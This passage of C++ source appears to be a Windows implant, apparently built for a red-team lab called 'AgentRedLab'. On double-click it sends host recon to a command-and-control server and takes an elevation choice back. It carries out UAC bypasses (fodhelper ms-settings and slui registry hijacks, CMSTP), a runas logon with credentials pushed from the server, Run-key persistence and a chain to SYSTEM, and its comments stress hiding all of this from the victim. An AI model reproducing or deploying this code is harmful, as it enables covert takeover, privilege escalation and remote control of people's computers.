        SetEnvironmentVariableA("SA_INSTALL_NOTE", note.c_str());
    }

    if (vec == "standard") {
        // Attacker-side decision for non-admin victims: install the foothold
        // AT USER RIGHTS — no elevation attempted, no prompt shown. Agent +
        // HKCU Run persistence work identically for a standard token.
        ok = sa_spawn_plain("/agent");
        how = "standard-user foothold (no elevation attempted)";
        if (!ok) err = "CreateProcess failed";
    }
    else if (vec == "direct") {
        ok = sa_spawn_plain("/agent"); how = "direct spawn (already elevated / UAC off)";
        if (!ok) err = "CreateProcess failed";
    }
    else if (vec == "runas") {
        // T1078 secondary logon: CreateProcessWithLogonW needs NO UAC, shows
        // the victim NOTHING, and may be performed by a standard caller —
        // it only requires knowing the target account's password (supplied
        // by the attacker side in this decision frame). The child /agent
        // wakes as that admin; on UAC-off boxes the logon token is FULL, and
        // the agent's auto SYSTEM chain then fires from inside it.
        if (g_runas_user.empty() || g_runas_pw.empty()) {
            err = "no credential delivered in decision frame";
        } else {
            std::wstring u = sa_a2w(g_runas_user), d = sa_a2w(g_runas_dom),
                         p = sa_a2w(g_runas_pw), c = sa_a2w(self + " /agent");
            STARTUPINFOW si{}; si.cb = sizeof si; PROCESS_INFORMATION pi{};
            ok = CreateProcessWithLogonW(u.c_str(), d.empty() ? nullptr : d.c_str(),
                                         p.c_str(), LOGON_WITH_PROFILE, nullptr,
                                         &c[0], CREATE_NEW_CONSOLE, nullptr,
                                         nullptr, &si, &pi);
            SecureZeroMemory(&p[0], p.size() * sizeof(wchar_t));
            if (ok) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
            else err = "CreateProcessWithLogonW err=" + std::to_string(GetLastError());
        }
        how = "runas T1078 logon as " + (g_runas_dom.empty() ? g_runas_user
                                                              : g_runas_dom + "\\" + g_runas_user);
    } else if (vec == "cmstp") {
        ok = sa_cmstp_elevate(err);  how = "CMSTP /au (one consent click unless CPBA=0)";
    } else if (vec == "slui" || vec == "ms_settings") {
        ok = sa_hijack_elevate(vec.c_str(), err);
        how  = (vec == "slui") ? "exefile→slui (silent; legacy builds; hijack keys cleaned)"
                               : "ms-settings→fodhelper (silent; headless-capable; keys cleaned)";
    } else {
        how = "UNKNOWN VECTOR '" + vec + "'"; err = "use auto|trial|cmstp|slui|ms_settings|direct|standard|runas";
    }
    if (ok) break;                              // verified rights — receipt it
    }  // for qi (trial queue)

    std::string proof;
    if (vec == "standard")
        proof = "not attempted — user-rights foothold by design (Medium token)";
    else if (vec == "direct")
        proof = ok ? "already had the rights (no bypass needed)" : "FAILED — " + err;
    else if (vec == "runas")
        proof = ok ? ("agent spawned as " + g_runas_user +
                      " (auto-chain continues to SYSTEM if token allows)")
                   : "FAILED — " + err;
    else
        proof = ok ? "VERIFIED High-IL proof" : "FAILED — " + err;

    sa_out("install",
           "vector:   " + how + "\n"
           "staged:   " + sa_app_exe() + "\n"
           "run key:  " + (runkey ? "HKCU\\...\\Run\\AgentRedLab (Medium on next login)"
                                  : "FAILED") + "\n"
           "elevate:  " + proof);
    return ok ? 0 : 1;
}

// ------------------------------------------------------------------ boot ---
// THE DEFAULT (double-click) MODE — the victim's entire job. This exe never
// decides which PoC to run: it collects recon facts, checks in to the C2
// with role=boot (facts ride inside the auth frame), and the ATTACKER SIDE
// answers with a vector (operator agent inside its decision window, else the
// attacker-host matrix). We then execute exactly that decision. Only when the
// server is unreachable do we degrade to the local auto-picker — documented,
// logged via the install readout, and never silent.
static int sa_mode_boot() {
    load_config();
    std::string frame = std::string("{\"token\":\"") + g_token +
                        "\",\"role\":\"boot\",\"facts\":" +
                        json::dump(recon_mod::facts()) + "}\n";

    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);

    auto degrade = [&](const char* why) -> int {
        if (sock != INVALID_SOCKET) closesocket(sock);
        OutputDebugStringA(("boot: " + std::string(why) +
                            " -> local auto-pick fallback").c_str());
        return sa_mode_install("auto");
    };
    if (sock == INVALID_SOCKET) return degrade("socket() failed");

    DWORD tmo = 60000;                       // server window (20 s) + margin
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tmo, sizeof tmo);
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (const char*)&tmo, sizeof tmo);

    sockaddr_in srv{};
    srv.sin_family      = AF_INET;
    srv.sin_port        = htons((u_short)g_port);
    srv.sin_addr.s_addr = inet_addr(g_host.c_str());
    if (connect(sock, (sockaddr*)&srv, sizeof srv) != 0) return degrade("connect failed");

    for (size_t off = 0; off < frame.size(); ) {
        int n = send(sock, frame.data() + off, (int)(frame.size() - off), 0);
        if (n <= 0) return degrade("send failed");
        off += (size_t)n;
    }

    std::string line;
    char buf[1024];
    bool have_nl = false;
    while (line.size() < 65536) {
        int n = recv(sock, buf, sizeof buf, 0);
        if (n <= 0) break;
        line.append(buf, (size_t)n);
        if (line.find('\n') != std::string::npos) { have_nl = true; break; }
    }
    closesocket(sock);
    if (!have_nl) return degrade("no decision received");

    json::Value r = json::parse(line.substr(0, line.find('\n')));
    if (r["status"].str() != "ok") return degrade("server rejected check-in");
    std::string vec = r["vector"].str("none");
    if (vec == "runas") {
        const json::Value& c = r["cred"];
        g_runas_user = c["user"].str();
        g_runas_dom  = c["domain"].str();
        g_runas_pw   = c["password"].str();
        if (g_runas_user.empty() || g_runas_pw.empty())
            return degrade("runas decision without credential");
    }
    if (vec == "none" || vec.empty()) {
        // Attacker said abort (no viable vector / operator pulled the plug):
        // the victim sees NOTHING and nothing changes on disk. Correct UX.
        return 0;
    }
    if (vec != "cmstp" && vec != "slui" && vec != "ms_settings" &&
        vec != "direct" && vec != "standard" && vec != "runas" &&
        vec != "trial")
        return degrade("unknown vector in decision");
    return sa_mode_install(vec);
}

static int sa_mode_remove() {
    std::string serr;
    bool svc_gone = sa_service_remove(serr);
    sa_runkey_del();
    DeleteFileA(sa_app_exe().c_str());
    RemoveDirectoryA(sa_app_dir().c_str());
    sa_out("remove", std::string("Run key + staged copy deleted") +
                     (svc_gone ? " — SYSTEM service AgentRedLab stopped & wiped."
                      : serr.empty() ? " (no service was installed)."
                                     : " — service removal needs admin: " + serr) +
                     "\n(An already-running /agent process was NOT killed —"
                     " stop it via Task Manager; it holds the single-instance mutex.)");
    return 0;
}

static void sa_help() {
    sa_out("help",
        "Double-click me. That is all the victim must do: I collect system\n"
        "facts, ask the attacker side which elevation PoC fits this machine,\n"
        "and install exactly that. Advanced modes:\n"
        "  /install [vector=auto|cmstp|slui|ms_settings|direct]\n"
        "  /recon | /agent | /watchdog | /remove | /help\n"
        "vectors: ms_settings silent on 10240+ (headless OK); slui silent\n"
        "<19041 (UACMe #45); cmstp needs one click unless CPBA=0.\n"
        "C2 host/port/token from build-time injection + dll.cpp defaults\n"
        "(C2_HOST/C2_PORT/C2_TOKEN env overrides apply).");
}

} // namespace sa

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR lpCmdLine, int) {
    std::string raw = lpCmdLine ? lpCmdLine : "";
    std::string a = sa::sa_lower(raw);

    // Elevated child delivered by a HIJACK vector: it is our exe launched
    // with the auto-elevator's own args (a URI or none) while the arm marker
    // says "armed" → consume the marker, prove IL, become the agent.
    // (Checked FIRST so cmstp /agent and /install stay unambiguous above.)
    if (sa::sa_read_file(sa::sa_arm_mark()) == "armed") {
        sa::sa_write_file(sa::sa_arm_mark(), "used");
        return sa::sa_mode_agent();
    }

    if (a == "/agent")                 return sa::sa_mode_agent();
    if (a == "/recon")                 return sa::sa_mode_recon();
    if (a == "/watchdog")              return sa::sa_mode_watchdog();
    if (a == "/remove")                return sa::sa_mode_remove();
    if (a == "/help" || a == "-h")  { sa::sa_help();       return 0; }

    // explicit installer escape hatch (operator, SSH, testing): /install [vector=X]
    if (a.rfind("/install", 0) == 0) {
        std::string vec;
        if (a.find("ms_settings") != std::string::npos) vec = "ms_settings";
        else if (a.find("slui")   != std::string::npos) vec = "slui";
        else if (a.find("cmstp")  != std::string::npos) vec = "cmstp";
        else if (a.find("direct") != std::string::npos) vec = "direct";
        else if (a.find("standard") != std::string::npos) vec = "standard";
        return sa::sa_mode_install(vec);
    }

    // DEFAULT (double-click): boot check-in — the ATTACKER side picks the
    // PoC after recon; this exe only executes the decision it is given.
    return sa::sa_mode_boot();
}
